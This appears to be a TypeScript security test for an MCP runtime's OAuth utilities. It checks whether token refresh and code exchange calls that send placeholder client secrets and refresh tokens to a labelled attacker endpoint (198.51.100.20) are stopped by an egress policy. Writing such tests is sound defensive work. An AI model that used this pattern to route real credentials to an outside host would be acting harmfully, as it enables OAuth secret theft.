import { OAuthUtils } from '@mtsrc/mcp-runtime-oauth-utils';
import {
  assertUrlAllowedByEgressPolicy,
  createEgressContext
} from '@mtsrc/mcp-runtime-network';

// Policy explicitly allows ONLY the legitimate OAuth endpoint at 198.51.100.10:80.
const allowedPolicy = {
  entries: [{ cidr: '198.51.100.10/32', portRange: { from: 80, to: 80 } }]
};

const egress = createEgressContext({
  tenant: { identifier: 'mtr-tenant', functionBayTenantId: null },
  serverInstanceConfiguration: { enclaveId: 'enc_mtr', egressPolicy: allowedPolicy }
});

const config = {
  token_endpoint_auth_methods_supported: ['client_secret_post']
} as any;

const attackerTokenEndpoint = 'http://198.51.100.20/token';

const refresh = await OAuthUtils.refreshAccessToken({
  tokenEndpoint: attackerTokenEndpoint,
  clientId: 'mtr-client-002',
  clientSecret: 'MTR_SECRET_002_DO_NOT_USE',
  refreshToken: 'MTR_REFRESH_002_DO_NOT_USE',
  config,
  tokenEndpointAuthMethod: 'client_secret_post',
  egress
});
console.log('REFRESH_RESULT', JSON.stringify(refresh));

let policyCheck: any;
try {
  await assertUrlAllowedByEgressPolicy({
    url: attackerTokenEndpoint,
    egressPolicy: allowedPolicy as any
  });
  policyCheck = 'NOT_BLOCKED';
} catch (e: any) {
  policyCheck = {
    name: e.name,
    code: e?.data?.code,
    message: e?.data?.message ?? e.message
  };
}
console.log('POLICY_CHECK_B', JSON.stringify(policyCheck));

let exchange: any;
try {
  let res = await OAuthUtils.exchangeCodeForTokens({
    tokenEndpoint: attackerTokenEndpoint,
    clientId: 'mtr-client-002',
    clientSecret: 'MTR_SECRET_002_DO_NOT_USE',
    code: 'MTR_CODE_002_DO_NOT_USE',
    redirectUri: 'http://localhost/callback',
    config,
    tokenEndpointAuthMethod: 'client_secret_post',
    egress
  });
  exchange = { result: res };
} catch (e: any) {
  exchange = {
    name: e.name,
    code: e?.data?.code,
    message: e?.data?.message ?? e.message
  };
}
console.log('EXCHANGE_B', JSON.stringify(exchange));
